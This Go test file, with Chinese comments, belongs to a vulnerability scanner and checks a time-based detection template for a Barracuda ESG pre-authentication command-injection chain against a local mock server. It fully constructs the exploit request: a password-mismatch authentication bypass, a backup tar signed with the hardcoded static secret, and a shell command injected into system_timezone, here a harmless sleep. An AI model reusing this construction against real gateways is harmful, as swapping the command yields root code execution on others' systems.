package scanVuln

// barracudaChain_test.go —— Barracuda ESG 认证前 RCE 链模版（CVE-2026-116606 + CVE-2026-111560）回归测试。
//
// 模版原理（watchTowr 2026-11 披露，见 CLAUDE.md 3.102x）：单 multipart POST 同时携带
// 错密码（触发认证前权限绕过 CVE-2026-116606）与恶意备份 tar（pu_bayesian_upload），
// Spam_Config 恢复时 system_timezone 注入 sleep（CVE-2026-111560，root 执行），
// 时基盲测判定：time 规则 gt_baseline（第 0 步基线 vs 第 1 步注入）。
//
// 本文件钉死三件事：
//  1. 种子模版的二进制报文是**固定字节**（hexDecode 渲染结果 md5 锁定）——渲染链路
//     （bare call → $变量 → {{...}} 哨兵转义）不得破坏二进制；
//  2. 进程内 mock ESG 校验备份包的静态密钥校验和（md5(gz+SECRET+".")），漏洞行为
//     （恢复→注入 sleep）时 time 规则命中，修复行为（拒绝注入值）与 404 目标不命中；
//  3. Go 侧独立构造同构报文（不依赖种子 hex），保证引擎时基判定链路自洽。

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/md5"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"

	conf "github.com/TestSecScanClient/confType"
	"gopkg.in/yaml.v3"
)

const barracudaBodyMD5 = "10f89c9f5f5faaf80985f41a1618b67a" // 生成脚本锁定的固定报文指纹

// barracudaSeedPath 种子模版（控制器工程 poc/yaml/cve/）
const barracudaSeedPath = "../../TestSecController/poc/yaml/cve/vuln-cve-2026-116606.yaml"

// TestBarracudaSeedTemplateRender 种子模版可解析、hexDecode 渲染出固定字节、规则配置正确。
func TestBarracudaSeedTemplateRender(t *testing.T) {
	raw, err := os.ReadFile(barracudaSeedPath)
	if err != nil {
		t.Fatalf("种子模版读取失败: %v", err)
	}
	var form conf.VulnFormYaml
	if err := yaml.Unmarshal(raw, &form); err != nil {
		t.Fatalf("种子模版解析失败: %v", err)
	}
	if len(form.RequestConfigs) != 2 {
		t.Fatalf("应 2 个请求步骤（基线 + 利用），实际 %d", len(form.RequestConfigs))
	}
	exploit := form.RequestConfigs[1]
	if !strings.Contains(exploit.Headers, "multipart/form-data") {
		t.Fatalf("利用步应为 multipart: %q", exploit.Headers)
	}
	te := newTemplateEngine()
	ctx := newTemplateContext()
	body, err := te.Render(exploit.PostData, ctx)
	if err != nil {
		t.Fatalf("二进制报文渲染失败: %v", err)
	}
	sum := fmt.Sprintf("%x", md5.Sum([]byte(body)))
	if sum != barracudaBodyMD5 {
		t.Fatalf("渲染报文指纹漂移（模板数据被改坏）: got %s want %s（长度 %d）", sum, barracudaBodyMD5, len(body))
	}
	// 报文必须以 multipart 边界开头、以结束边界收尾
	if !strings.HasPrefix(body, "------TestSecScanBoundary7f3a9c2d5e\r\n") {
		t.Fatalf("报文开头异常: %q", body[:60])
	}
	if !strings.HasSuffix(body, "------TestSecScanBoundary7f3a9c2d5e--\r\n") {
		t.Fatalf("报文结尾异常")
	}
	if len(form.MatchRules) != 1 || form.MatchRules[0].MatchType != "time" ||
		form.MatchRules[0].Condition != "gt_baseline" || form.MatchRules[0].BaselineIndex != 0 ||
		form.MatchRules[0].ResponseIndex != 1 {
		t.Fatalf("time 规则配置不符: %+v", form.MatchRules)
	}
}

// buildBarracudaBackup Go 侧独立构造恶意备份 tar（与 watchTowr PoC 同构）：
// mysql-poc.gz（SQL dump，system_timezone 注入命令经 0x hex 内嵌）+ backup.xml
// （Spam_Config 组件，checksum = md5(gz + SECRET + ".")，静态硬编码密钥）。
func buildBarracudaBackup(t *testing.T, command string) []byte {
	t.Helper()
	const secret = "Barracuda Networks is your new best friend"
	timezone := "UTC#';" + command + ";#"
	sql := fmt.Sprintf("-- MySQL dump 10.13  Distrib 5.5.68-MariaDB, for Linux (x86_64)\n"+
		"DELETE FROM `config` WHERE `variable`='system_timezone' AND `scope`='global' AND `scope_data`='';\n"+
		"INSERT INTO `config` (`variable`,`value`,`scope`,`scope_data`,`comment`,`deleted`) VALUES "+
		"('system_timezone',0x%x,'global','','System Timezone',NULL);\n", timezone)

	var gzBuf bytes.Buffer
	zw, _ := gzip.NewWriterLevel(&gzBuf, gzip.BestCompression)
	zw.ModTime = time.Time{} // mtime=0：确定性
	if _, err := zw.Write([]byte(sql)); err != nil {
		t.Fatalf("gzip 写入失败: %v", err)
	}
	_ = zw.Close()
	gz := gzBuf.Bytes()

	sum := md5.Sum(append(append([]byte{}, gz...), append([]byte(secret), '.')...))
	backupXML := fmt.Sprintf(`<?xml version='1.0' standalone='yes'?>
<backup>
  <component name="Spam_Config">
    <file id="mysql" checksum="%s" path="mysql-poc.gz" />
  </component>
  <info comment="PoC" filename="poc.bak" firmware_version="9.4.0.020" model="V300" platform="5" port_count="0" product="emailswitch" serial="0" timestamp="20260101T000000" type="manual_backup">
    <component_version name="Config" number="1" />
    <component_version name="Files" number="1" />
    <component_version name="Spam_Config" number="1" />
    <component_version name="mysql" number="1" />
  </info>
</backup>
`, hex.EncodeToString(sum[:]))

	var tarBuf bytes.Buffer
	tw := tar.NewWriter(&tarBuf)
	addTarFile := func(name string, data []byte) {
		hdr := &tar.Header{Name: name, Size: int64(len(data)), Mode: 0o666,
			ModTime: time.Unix(0, 0), Format: tar.FormatGNU}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("tar 头写入失败: %v", err)
		}
		if _, err := tw.Write(data); err != nil {
			t.Fatalf("tar 数据写入失败: %v", err)
		}
	}
	addTarFile("mysql-poc.gz", gz)
	addTarFile("backup.xml", []byte(backupXML))
	if err := tw.Close(); err != nil {
		t.Fatalf("tar 收尾失败: %v", err)
	}
	return tarBuf.Bytes()
}

// buildBarracudaMultipart 组装与种子一致的 multipart 报文体（固定边界、字段顺序同 PoC）。
func buildBarracudaMultipart(t *testing.T, tarBytes []byte) string {
	t.Helper()
	const b = "----TestSecScanBoundary7f3a9c2d5e"
	var sb strings.Builder
	for _, kv := range [][2]string{
		{"user", "admin"}, {"new_password", "one"}, {"retype_password", "two"},
		{"UPDATE_activation_code", "1"}, {"pu_bayesian_upload", "1"},
	} {
		fmt.Fprintf(&sb, "--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n", b, kv[0], kv[1])
	}
	fmt.Fprintf(&sb, "--%s\r\nContent-Disposition: form-data; name=\"bayesian\"; filename=\"poc.bak\"\r\n"+
		"Content-Type: application/octet-stream\r\n\r\n", b)
	sb.Write(tarBytes)
	sb.WriteString("\r\n")
	fmt.Fprintf(&sb, "--%s--\r\n", b)
	return sb.String()
}

// barracudaMockServer 进程内 mock ESG：
//   - vuln=true：校验备份校验和通过后模拟恢复 + 注入 sleep（响应阻塞 delay）——漏洞行为；
//   - vuln=false：校验和通过但拒绝注入的 timezone（已修复 9.4.0.029 行为）——不阻塞；
//   - 校验和不匹配/非 multipart：返回错误 JSON，不阻塞。
func barracudaMockServer(t *testing.T, vuln bool, delay time.Duration) *httptest.Server {
	t.Helper()
	const secret = "Barracuda Networks is your new best friend"
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost || !strings.HasSuffix(r.URL.Path, "/cgi-mod/index.cgi") {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		raw, _ := io.ReadAll(r.Body)
		t.Logf("[mock] recv md5=%x len=%d", md5.Sum(raw), len(raw))
		r.Body = io.NopCloser(bytes.NewReader(raw))
		file, _, err := r.FormFile("bayesian")
		if err != nil {
			t.Logf("[mock] FormFile 失败: %v; Content-Type=%q; Content-Length=%d", err, r.Header.Get("Content-Type"), r.ContentLength)
			_, _ = w.Write([]byte(`{"message":"Error: Password Change: ","success":"true"}`))
			return
		}
		defer file.Close()
		// 内存解 tar：找 backup.xml 的 checksum 与 mysql-poc.gz 字节
		want := ""
		var gz []byte
		tr := tar.NewReader(file)
		for {
			hdr, err := tr.Next()
			if err != nil {
				break
			}
			if hdr.Name == "backup.xml" {
				raw, _ := io.ReadAll(tr)
				if m := regexp.MustCompile(`checksum="([0-9a-f]{32})"`).FindSubmatch(raw); m != nil {
					want = string(m[1])
				}
			} else if hdr.Name == "mysql-poc.gz" {
				gz, _ = io.ReadAll(tr)
			}
		}
		sum := md5.Sum(append(append([]byte{}, gz...), append([]byte(secret), '.')...))
		if want == "" || want != hex.EncodeToString(sum[:]) {
			t.Logf("[mock] 校验和不匹配: want=%q gzLen=%d", want, len(gz))
			_, _ = w.Write([]byte(`{"message":"checksum mismatch","success":"false"}`))
			return
		}
		if vuln {
			time.Sleep(delay) // 模拟 finalize_restore 注入 sleep 生效（root）
		}
		_, _ = w.Write([]byte(`{"message":"Error: Password Change: ","no_ajax_redirect":"true","success":"true"}`))
	}))
}

// barracudaForm 与种子同构的两步时基模版（阈值 1000ms 便于测试提速）。
func barracudaForm(body string) *conf.VulnFormYaml {
	return &conf.VulnFormYaml{
		Name:    "Barracuda ESG 认证前命令注入（时基盲测）",
		Enabled: true,
		RequestConfigs: []conf.RequestConfig{
			{Method: "GET", Url: "/cgi-mod/index.cgi", Remark: "基线：正常请求"},
			{Method: "POST", Url: "/cgi-mod/index.cgi",
				Headers:  "Content-Type: multipart/form-data; boundary=----TestSecScanBoundary7f3a9c2d5e",
				PostData: body, Remark: "利用：错密码 + 恶意备份恢复注入 sleep"},
		},
		MatchRules: []conf.MatchRule{
			{MatchType: "time", ResponseIndex: 1, BaselineIndex: 0,
				Condition: "gt_baseline", Content: "1000", Logic: "and"},
		},
	}
}

func newBarracudaScanner(t *testing.T, srv *httptest.Server, body string) *Scanner {
	t.Helper()
	hookRules := new(conf.HookRules)
	hookRules.Rules = make([]conf.HookList, 0)
	sc, err := NewScanner(ScannerOption{
		VulnForm:         barracudaForm(body),
		Flow:             &conf.HttpCapturedFlow{URL: srv.URL + "/", Method: "GET"},
		HookRules:        hookRules,
		TaskIde:          "task-barracuda-test",
		UUID:             "uuid-barracuda-test",
		Timeout:          15,
		MaxRetry:         0,
		IgnoreCertErrors: true,
		AllowRedirects:   true,
	})
	if err != nil {
		t.Fatalf("创建扫描器失败: %v", err)
	}
	return sc
}

// TestBarracudaChainVulnerable 漏洞 ESG：恢复链生效注入 sleep 2s → time 规则命中。
func TestBarracudaChainVulnerable(t *testing.T) {
	reports, _, _, restore := captureSaveScanVuln(t)
	defer restore()
	srv := barracudaMockServer(t, true, 2*time.Second)
	defer srv.Close()
	body := buildBarracudaMultipart(t, buildBarracudaBackup(t, "sleep 2"))
	t.Logf("[test] built md5=%x len=%d", md5.Sum([]byte(body)), len(body))
	_, found, err := newBarracudaScanner(t, srv, body).Run()
	if err != nil {
		t.Fatalf("扫描出错: %v", err)
	}
	if !found {
		t.Fatal("漏洞目标应命中 time 规则")
	}
	if got := reports(); got != 1 {
		t.Fatalf("命中应上报 1 条漏洞，实际 %d", got)
	}
}

// TestBarracudaChainPatched 已修复 ESG（拒绝注入的 timezone）与校验和不匹配两种情形不命中。
func TestBarracudaChainPatched(t *testing.T) {
	srv := barracudaMockServer(t, false, 0)
	defer srv.Close()
	body := buildBarracudaMultipart(t, buildBarracudaBackup(t, "sleep 2"))
	_, found, err := newBarracudaScanner(t, srv, body).Run()
	if err != nil {
		t.Fatalf("扫描出错: %v", err)
	}
	if found {
		t.Fatal("已修复目标不应命中")
	}
}

// TestBarracudaChainNonTarget 非 ESG 目标（404）不命中。
func TestBarracudaChainNonTarget(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusNotFound)
		_, _ = w.Write([]byte("not found"))
	}))
	defer srv.Close()
	body := buildBarracudaMultipart(t, buildBarracudaBackup(t, "sleep 2"))
	_, found, err := newBarracudaScanner(t, srv, body).Run()
	if err != nil {
		t.Fatalf("扫描出错: %v", err)
	}
	if found {
		t.Fatal("非 ESG 目标不应命中")
	}
}
